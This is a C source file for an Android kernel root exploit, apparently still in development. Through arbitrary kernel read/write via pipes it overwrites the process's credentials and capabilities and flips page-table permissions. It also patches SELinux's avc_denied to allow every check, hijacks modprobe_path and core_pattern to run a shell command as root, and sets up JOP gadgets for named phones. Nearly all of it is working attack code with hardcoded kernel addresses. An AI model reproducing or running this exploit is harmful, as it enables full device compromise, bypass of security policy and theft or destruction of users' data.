#include <sched.h>
#include <sys/wait.h>
#include <unistd.h>
#include <signal.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <fcntl.h>
#include <inttypes.h>

#include "threadinfo.h"
#include "sid.h"
#include "getroot.h"

#define __user
#define __kernel

#define QUOTE(str) #str
#define TOSTR(str) QUOTE(str)
#define ASMMAGIC (0xBEEFDEAD)

int read_at_address_pipe(void* address, void* buf, ssize_t len)
{
	int ret = 1;
	int pipes[2];

	if(pipe(pipes))
		return 1;

	if(write(pipes[1], address, len) != len)
		goto end;
	if(read(pipes[0], buf, len) != len)
		goto end;

	ret = 0;
end:
	close(pipes[1]);
	close(pipes[0]);
	return ret;
}

int write_at_address_pipe(void* address, void* buf, ssize_t len)
{
	int ret = 1;
	int pipes[2];

	if(pipe(pipes))
		return 1;

	if(write(pipes[1], buf, len) != len)
		goto end;
	if(read(pipes[0], address, len) != len)
		goto end;

	ret = 0;
end:
	close(pipes[1]);
	close(pipes[0]);
	return ret;
}


static void sx_readstr(unsigned int a, char *out, int max) {
	int i;
	out[0] = 0;
	if (!a) return;
	for (i = 0; i + 4 <= max; i += 4) {
		unsigned int w = 0; int jj;
		if (read_at_address_pipe((void *)(a + i), &w, 4)) break;
		for (jj = 0; jj < 4 && i + jj < max; jj++) {
			char c = (char)((w >> (8 * jj)) & 0xff);
			out[i + jj] = c;
			if (c == 0) return;
		}
	}
	out[max - 1] = 0;
}

inline int writel_at_address_pipe(void* address, unsigned long val)
{
	return write_at_address_pipe(address, &val, sizeof(val));
}

int modify_task_cred_uc(struct thread_info* __kernel info)
{
	unsigned int i;
	unsigned long val;
	struct cred* __kernel cred = NULL;
	struct thread_info ti;
	struct task_security_struct* __kernel security = NULL;
	struct task_struct_partial* __user tsp;
	unsigned long cred_field = 0;

	if(read_at_address_pipe(info, &ti, sizeof(ti)))
		return 1;

	tsp = malloc(sizeof(*tsp));
	if (!tsp)
		return -ENOMEM;

	for(i = 0; i < 0x600; i+= sizeof(void*))
	{
		struct task_struct_partial* __kernel t = (struct task_struct_partial*)((void*)ti.task + i);
		if(read_at_address_pipe(t, tsp, sizeof(*tsp)))
			break;

		if (is_cpu_timer_valid(&tsp->cpu_timers[0])
			&& is_cpu_timer_valid(&tsp->cpu_timers[1])
			&& is_cpu_timer_valid(&tsp->cpu_timers[2])
			&& tsp->real_cred == tsp->cred)
		{
			cred = tsp->cred;
			cred_field = (unsigned long)ti.task + i;
			break;
		}
	}

	free(tsp);
	if(cred == NULL)
		return 1;

	/* From here: task_struct_partial was matched at cred_field:
	 *   +0 : cpu_timers[0] ... +24 : real_cred, +28 : cred  */
	{
		unsigned int oldu = 0, olde = 0;
		read_at_address_pipe(&cred->uid, &oldu, 4);
		read_at_address_pipe(&cred->euid, &olde, 4);
		printf("    [dbg] cred=%p uid=%u euid=%u field=%lx\n",
		       cred, oldu, olde, cred_field);
	}

	/* ---- PTE walk + flip: make the cred page writable ---- */
	{
		unsigned long va = (unsigned long)cred;
		unsigned long pgd_base = 0xc0004000UL;   /* non-LPAE swapper_pg_dir */
		unsigned long idx = (va >> 21) & 0x7ff;
		unsigned int e[2] = {0, 0};
		unsigned int w, pte_lin = 0, pte_hw = 0;
		int r1, r2, r3;

		r1 = read_at_address_pipe((void *)(pgd_base + idx * 8), e, 8);
		printf("    [dbg] pgd idx=%lx r=%d lo=%08x hi=%08x\n", idx, r1, e[0], e[1]);
		w = (va & 0x100000) ? e[1] : e[0];
		printf("    [dbg] pgd word=%08x type=%u\n", w, w & 3);
		if ((w & 3) == 2) {
			/* 1MB section mapping (AP=101 RO, APX=15). Clear APX -> priv RW. */
			unsigned long waddr = pgd_base + idx * 8 + ((va & 0x100000) ? 4 : 0);
			unsigned int nw = w & ~0x8000u;
			int rw = write_at_address_pipe((void *)waddr, &nw, 4);
			printf("    [dbg] sect flip at %lx wr=%d nw=%08x\n", waddr, rw, nw);
			if (!rw) {
				int k, j;
				{
					cpu_set_t set;
					CPU_ZERO(&set);
					CPU_SET(0, &set);
					sched_setaffinity(0, sizeof(set), &set);
				}
				for (k = 0; k < 3; k++) {
					int nf = 0;
					for (j = 0; j < 300; j++) {
						pid_t c = fork();
						if (c == 0) _exit(0);
						if (c > 0) { int st; waitpid(c, &st, 0); nf++; }
					}
					printf("    [dbg] fork storm %d nf=%d\n", k, nf);
					{
						unsigned int z = 0;
						int r4 = write_at_address_pipe(&cred->uid, &z, 4);
						printf("    [dbg] storm %d uid wr=%d getuid=%d\n", k, r4, getuid());
						if (!r4) break;
					}
				}
				if (getuid() == 0) {
					unsigned int z = 0;
					int r5 = write_at_address_pipe((char *)cred + 20, &z, 4); /* euid */
					int r6 = write_at_address_pipe((char *)cred + 28, &z, 4); /* fsuid */
					printf("    [dbg] euid write=%d geteuid=%d fsuid write=%d\n",
					       r5, geteuid(), r6);
					{
						unsigned int ff[2] = {0xffffffffu, 0xffffffffu};
						int rc1 = write_at_address_pipe((char *)cred + 56, ff, 8); /* cap_effective */
						int rc2 = write_at_address_pipe((char *)cred + 48, ff, 8); /* cap_permitted */
						int rc3 = write_at_address_pipe((char *)cred + 64, ff, 8); /* cap_bset */
						printf("    [dbg] caps eff wr=%d perm wr=%d bset wr=%d\n", rc1, rc2, rc3);
					}
				}
				{
					/* SELinux ALWAYS_ENFORCE: try switching our task_security_struct
					 * sid to the kernel domain (1) so block devices open. */
					unsigned int secptr = 0, sid = 0;
					int rs1 = read_at_address_pipe((char *)cred + 92, &secptr, 4);
					printf("    [dbg] cred->security r=%d ptr=%08x\n", rs1, secptr);
					if (!rs1 && secptr != 0) {
						int rs2 = read_at_address_pipe((void *)(secptr + 4), &sid, 4);
						printf("    [dbg] tsec sid r=%d = %u\n", rs2, sid);
						{
							unsigned int nsid = 1;
							int rs3 = write_at_address_pipe((void *)(secptr + 4), &nsid, 4);
							unsigned int sid2 = 0;
							read_at_address_pipe((void *)(secptr + 4), &sid2, 4);
							printf("    [dbg] sid write=%d now=%u\n", rs3, sid2);
						}
					}
					{
						int tf = open("/dev/block/mmcblk0", O_RDWR);
						printf("    [dbg] kern-dom open mmcblk0 fd=%d errno=%d\n", tf, errno);
						if (tf >= 0) close(tf);
					}
					{
						/* policydb (0xc1ba2124) -> sym_val_to_name[SYM_TYPES=3] at +80: flex_array of char* */
						unsigned int fa = 0, meta[4] = {0, 0, 0, 0};
						char nm[64];
						unsigned int tv, total, per;
						if (!read_at_address_pipe((void *)0xc1ba2174UL, &fa, 4) && fa) {
							read_at_address_pipe((void *)fa, meta, 16);
							per = meta[2] ? meta[2] : 1024;
							total = meta[1]; if (total > 6000) total = 6000;
							printf("  [types] fa=%08x esize=%u total=%u per=%u\n", fa, meta[0], meta[1], per);
							for (tv = 1; tv <= total; tv++) {
								unsigned int idx = tv - 1, part = 0, p = 0, partnr = idx / per, off = idx % per;
								if (read_at_address_pipe((void *)(fa + 16 + partnr * 4), &part, 4) || !part) continue;
								if (read_at_address_pipe((void *)(part + off * 4), &p, 4) || !p) continue;
								sx_readstr(p, nm, 63);
								if (!strcmp(nm, "vold") || !strcmp(nm, "init") || !strcmp(nm, "recovery") || !strcmp(nm, "install_recovery") || !strcmp(nm, "uncrypt") || !strcmp(nm, "healthd") || !strcmp(nm, "system_server") || !strcmp(nm, "adbd"))
									printf("  [types] type=%u name=%s\n", tv, nm);
							}
						
						}
						/* walk sidtab (0xc1ba2234) read-only and print sids whose type matches the candidates */
						{
							unsigned int st = 0xc1ba2234UL, htab = 0, nel = 0, nsid = 0, bidx, done = 0;
							read_at_address_pipe((void *)st, &htab, 4);
							read_at_address_pipe((void *)(st + 4), &nel, 4);
							read_at_address_pipe((void *)(st + 8), &nsid, 4);
							printf("  [sidtab] htab=%08x nel=%u next=%u\n", htab, nel, nsid);
							if (htab > 0xc0000000u && htab < 0xf0000000u) {
								for (bidx = 0; bidx < 128; bidx++) {
									unsigned int np = 0, nn = 0;
									read_at_address_pipe((void *)(htab + bidx * 4), &np, 4);
									while (np > 0xc0000000u && np < 0xf0000000u && nn < 64) {
										unsigned int sn = 0, ctxv[3] = {0, 0, 0}, nxp = 0;
										read_at_address_pipe((void *)np, &sn, 4);
										read_at_address_pipe((void *)(np + 4), ctxv, 12);
										read_at_address_pipe((void *)(np + 48), &nxp, 4);
										if (ctxv[2] == 1170 || ctxv[2] == 611 || ctxv[2] == 318 || ctxv[2] == 567 || ctxv[2] == 401 || ctxv[2] == 610 || ctxv[2] == 10 || ctxv[2] == 235)
											printf("  [sidtab] type=%u sid=%u role=%u\n", ctxv[2], sn, ctxv[1]);
										np = nxp; nn++; done++;
									}
								}
								printf("  [sidtab] walk done total=%d\n", done);
							}
						}
					}
				}
				/* patch SEC_RESTRICT_FORK deny string "/data/" @ 0xc1011d3e */
				{
					unsigned long sva = 0xc1011d3eUL;
					unsigned long sidx = (sva >> 21) & 0x7ff;
					unsigned int se[2] = {0, 0};
					unsigned int sw;
					int r7 = read_at_address_pipe((void *)(0xc0004000UL + sidx * 8), se, 8);
					sw = (sva & 0x100000) ? se[1] : se[0];
					printf("    [dbg] rodata idx=%lx r=%d lo=%08x hi=%08x type=%u\n",
					       sidx, r7, se[0], se[1], sw & 3);
					if ((sw & 3) == 2) {
						unsigned long waddr = 0xc0004000UL + sidx * 8 + ((sva & 0x100000) ? 4 : 0);
						unsigned int nw = sw & ~0x8000u;
						int rw2 = write_at_address_pipe((void *)waddr, &nw, 4);
						printf("    [dbg] rodata flip at %lx wr=%d nw=%08x\n", waddr, rw2, nw);
						if (!rw2) {
							int k, j;
							cpu_set_t set2;
							CPU_ZERO(&set2); CPU_SET(0, &set2);
							sched_setaffinity(0, sizeof(set2), &set2);
							for (k = 0; k < 4; k++) {
								int r8, nfk = 0;
								char xs[6];
								memcpy(xs, "Xata/", 6);
								for (j = 0; j < 300; j++) {
									pid_t c = fork();
									if (c == 0) _exit(0);
									if (c > 0) { int st; waitpid(c, &st, 0); nfk++; }
								}
								r8 = write_at_address_pipe((void *)sva, xs, 6);
								printf("    [dbg] str patch %d nfk=%d wr=%d\n", k, nfk, r8);
								if (!r8) break;
							}
						}
					}
				}
				/* patch avc_denied @ 0xc0b8d218: "mov r0,#0; bx lr" -> every avc check allowed */
				{
					unsigned long ava = 0xc0b8d218UL;
					unsigned long aidx = (ava >> 21) & 0x7ff;
					unsigned int ae[2] = {0, 0};
					unsigned int aw;
					int ar = read_at_address_pipe((void *)(0xc0004000UL + aidx * 8), ae, 8);
					aw = (ava & 0x100000) ? ae[1] : ae[0];
					printf("    [dbg] avc idx=%lx r=%d lo=%08x hi=%08x type=%u\n", aidx, ar, ae[0], ae[1], aw & 3);
					if ((aw & 3) == 2) {
						unsigned long awaddr = 0xc0004000UL + aidx * 8 + ((ava & 0x100000) ? 4 : 0);
						unsigned int anw = aw & ~0x8000u;
						int arw = write_at_address_pipe((void *)awaddr, &anw, 4);
						printf("    [dbg] avc flip at %lx wr=%d nw=%08x\n", awaddr, arw, anw);
						if (!arw) {
							int k, j2;
							cpu_set_t set3;
							CPU_ZERO(&set3); CPU_SET(0, &set3);
							sched_setaffinity(0, sizeof(set3), &set3);
							for (k = 0; k < 4; k++) {
								int ap = 0, nfk = 0;
								unsigned char apb[8] = {0x00, 0x00, 0xA0, 0xE3, 0x1E, 0xFF, 0x2F, 0xE1};
								for (j2 = 0; j2 < 300; j2++) {
									pid_t c = fork();
									if (c == 0) _exit(0);
									if (c > 0) { int st; waitpid(c, &st, 0); nfk++; }
								}
								ap = write_at_address_pipe((void *)ava, apb, 8);
								printf("    [dbg] avc patch %d nfk=%d wr=%d\n", k, nfk, ap);
								if (!ap) break;
							}
						}
					}
				}
				{
					int tf = open("/dev/block/mmcblk0", O_RDWR);
					printf("    [dbg] avcpatched open mmcblk0 fd=%d errno=%d\n", tf, errno);
					if (tf >= 0) close(tf);
				}
			}
		}
		if ((w & 3) == 1) {
			unsigned long hwtab = w & 0xfffffc00UL;
			unsigned long half = (va >> 20) & 1;
			unsigned long ptepage = hwtab - (half ? 3072 : 2048);
			unsigned long pidx = (va >> 12) & 0x1ff;
			unsigned long lpt = 0xc0000000UL + ptepage + pidx * 4;
			unsigned long hpt = 0xc0000000UL + hwtab + ((va >> 12) & 0xff) * 4;

			r2 = read_at_address_pipe((void *)lpt, &pte_lin, 4);
			r3 = read_at_address_pipe((void *)hpt, &pte_hw, 4);
			printf("    [dbg] ptepage=%lx lpt=%lx r=%d val=%08x | hpt=%lx r=%d val=%08x\n",
			       ptepage, lpt, r2, pte_lin, hpt, r3, pte_hw);

			/* flip: linux pte DIRTY(6)=1, RDONLY(7)=0; hw pte APX(9)=0 */
			{
				unsigned int nl = (pte_lin | 0x40) & ~0x80u;
				unsigned int nh = pte_hw & ~0x200u;
				r2 = write_at_address_pipe((void *)lpt, &nl, 4);
				r3 = write_at_address_pipe((void *)hpt, &nh, 4);
				printf("    [dbg] flip write l=%d h=%d (nl=%08x nh=%08x)\n", r2, r3, nl, nh);
			}
			/* TLB thrash to evict stale RO entry */
			{
				unsigned char *buf = malloc(8 * 1024 * 1024);
				if (buf) {
					unsigned long i;
					for (i = 0; i < 8 * 1024 * 1024; i += 4096) buf[i] = 1;
					free(buf);
				}
			}
			{
				unsigned int z = 0;
				int r4 = write_at_address_pipe(&cred->uid, &z, 4);
				printf("    [dbg] after flip uid write=%d getuid=%d\n", r4, getuid());
			}
		}
	}

	/* The cred lives in the RO cred pool (writes EFAULT), so instead
	 * overwrite modprobe_path (kernel .data, writable) and let
	 * request_module() run our script as root (trigger: exec a file whose
	 * first 4 bytes are non-printable -> binfmt-XXXX request_module). */
	{
		char mp[32];
		int wr;
		memset(mp, 0, sizeof(mp));
		strcpy(mp, "/data/local/tmp/mp");
		wr = write_at_address_pipe((void *)0xc1444d18UL, mp, sizeof(mp));
		printf("    [dbg] modprobe_path write=%d (cred=%p uid=%u)\n", wr, cred, 2000u);
		wr = write_at_address_pipe((void *)0xc1ba33a0UL, mp, sizeof(mp));
		printf("    [dbg] uevent_helper write=%d\n", wr);
		{
			char cp[64];
			memset(cp, 0, sizeof(cp));
			strcpy(cp, "|/system/bin/sh -c id>/data/local/tmp/mp.out");
			wr = write_at_address_pipe((void *)0xc145c7f4UL, cp, sizeof(cp));
			printf("    [dbg] core_pattern write=%d\n", wr);
		}
	}
	return 0;
	return 0;
end:
	return 0;
}

#if !(__LP64__)

struct thread_info* patchaddrlimit()
{
	struct thread_info* ti = current_thread_info();
	ti->addr_limit = -1;
	return ti;
}

#else

void preparejop(void** addr, void* jopret)
{
	unsigned int i;
	for(i = 0; i < (0x1000 / sizeof(int)); i++)
		((int*)addr)[i] = 0xDEAD;

/*
load frame pointer into x0, x0 is mmap address
LOAD:FFFFFFC0003C66E0                 LDR             X1, [X0,#0x210]
LOAD:FFFFFFC0003C66E4                 CBZ             X1, loc_FFFFFFC0003C66F0
LOAD:FFFFFFC0003C66E8                 ADD             X0, X29, #0x78
LOAD:FFFFFFC0003C66EC                 BLR             X1
*/
	addr[66] = jopret; //[X0, #0x210]

/* Xperia M5
.text:FFFFFFC0001E06FC                 LDR             X1, [X0,#8]
.text:FFFFFFC0001E0700                 CBZ             X1, loc_FFFFFFC0001E070C
.text:FFFFFFC0001E0704                 ADD             X0, X29, #0x10
.text:FFFFFFC0001E0708                 BLR             X1
*/
	addr[1] = jopret; //[X0,#8]

/* LG Nexus 5X
0xffffffc0003ee4f0      011040f9       ldr x1, [x0, 0x20]
0xffffffc0003ee4f4      a0430191       add x0, x29, 0x50
0xffffffc0003ee4f8      20003fd6       blr x1
*/
	addr[4] = jopret; //[x0, 0x20]
}

#endif
